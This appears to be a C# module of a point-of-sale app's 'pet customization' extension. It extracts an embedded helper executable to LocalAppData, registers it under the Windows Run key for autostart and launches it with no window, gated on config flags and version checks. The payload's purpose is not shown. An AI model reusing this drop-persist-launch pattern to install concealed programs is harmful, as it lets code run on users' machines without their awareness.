using System.Diagnostics;
using System.Security.Cryptography;
using System.Text;
using Microsoft.Win32;
using LealInfoPDV;

namespace LealInfoPDV.PetCustomization;

internal static class Background
{
    const string RunKey=@"Software\Microsoft\Windows\CurrentVersion\Run";
    static int started;
    static string Hash(Stream s)=>Convert.ToHexString(SHA256.HashData(s)).ToLowerInvariant();
    static string FileHash(string p){using var f=File.OpenRead(p);return Hash(f);}
    static bool Same(string a,string b)=>String.Equals(a,b,StringComparison.OrdinalIgnoreCase);
    static void NoLink(string p)
    {
        if((File.Exists(p)||Directory.Exists(p))&&(File.GetAttributes(p)&FileAttributes.ReparsePoint)!=0)throw new IOException("Redirected path");
    }
    static string Ini(string file,string key)
    {
        NoLink(file);
        if(!File.Exists(file)||new FileInfo(file).Length>65536)return "";
        return File.ReadLines(file).FirstOrDefault(x=>x.StartsWith(key+"=",StringComparison.OrdinalIgnoreCase))?[(key.Length+1)..]??"";
    }
    internal static void Ensure()
    {
        if(!Profile.Allowed()||Interlocked.Exchange(ref started,1)!=0)return;
        _=Task.Run(async ()=>{
            bool launched=false;
            try {launched=await Start();}
            catch { /* do not interrupt the PDV or log credentials */ }
            finally { if(!launched) Interlocked.Exchange(ref started,0); }
        });
    }
    static async Task<bool> Start()
    {
        var app=Path.GetFullPath(Path.Combine(AppContext.BaseDirectory,"LealInfoPDV.exe"));
        if(!Same(Environment.ProcessPath??"",app)||!app.StartsWith(Path.GetFullPath(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles))+Path.DirectorySeparatorChar,StringComparison.OrdinalIgnoreCase))return false;
        var core=typeof(IPetExtension).Assembly.Location;
        if(FileVersionInfo.GetVersionInfo(core).FileVersion!="10.473.0.0")return false;
        var key="LealInfoPDV.Notificador."+Convert.ToHexString(SHA256.HashData(Encoding.UTF8.GetBytes(app.ToUpperInvariant())))[..16];
        var folder=Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),"LealInfoPDV","Notificador",key);
        var config=Path.Combine(folder,"agent.ini");
        for(int i=0;i<30;i++){
            if(Ini(config,"Identity")=="014"&&Same(Ini(config,"Application"),app)&&Ini(config,"PetUpdatesEnabled")=="1")break;
            await Task.Delay(1000);
        }
        if(!Profile.Allowed()||Ini(config,"Identity")!="014"||!Same(Ini(config,"Application"),app)||Ini(config,"PetUpdatesEnabled")!="1")return false;
        NoLink(folder);
        using var resource=typeof(Background).Assembly.GetManifestResourceStream("LealInfoPDV.PetOffer014.Helper")!;
        var digest=Hash(resource);resource.Position=0;
        var parent=Path.Combine(folder,"pet-offer-014");NoLink(parent);Directory.CreateDirectory(parent);
        var target=Path.Combine(parent,digest[..16]);NoLink(target);Directory.CreateDirectory(target);
        var exe=Path.Combine(target,"LealInfoPDV.PetOffer014.exe");NoLink(exe);
        if(!File.Exists(exe)||FileHash(exe)!=digest)
        {
            var temp=Path.Combine(target,Guid.NewGuid().ToString("N")+".tmp");
            try {using(var output=new FileStream(temp,FileMode.CreateNew,FileAccess.Write,FileShare.None))resource.CopyTo(output);
                 if(FileHash(temp)!=digest)throw new IOException("Helper integrity");File.Move(temp,exe,true);}
            finally{File.Delete(temp);}
        }
        if(FileHash(exe)!=digest||!Profile.Allowed())return false;
        // Follow original native notifier preference, never modify the original Run value.
        var prefs=Path.Combine(folder,"preferences.ini");NoLink(prefs);
        using(var run=Registry.CurrentUser.OpenSubKey(RunKey,true))
        {
            var name="LealInfoPDV.PetOffer014."+key;
            if(run?.GetValue(key) is string&&Ini(prefs,"StartupEnabled")!="0")
            {
                var command="\""+exe+"\" --startup";
                if(command.Length<=260)run.SetValue(name,command,RegistryValueKind.String);
            }
            else run?.DeleteValue(name,false);
        }
        using var child=Process.Start(new ProcessStartInfo(exe){UseShellExecute=false,CreateNoWindow=true,ArgumentList={app,config}});
        return child is not null;
    }
}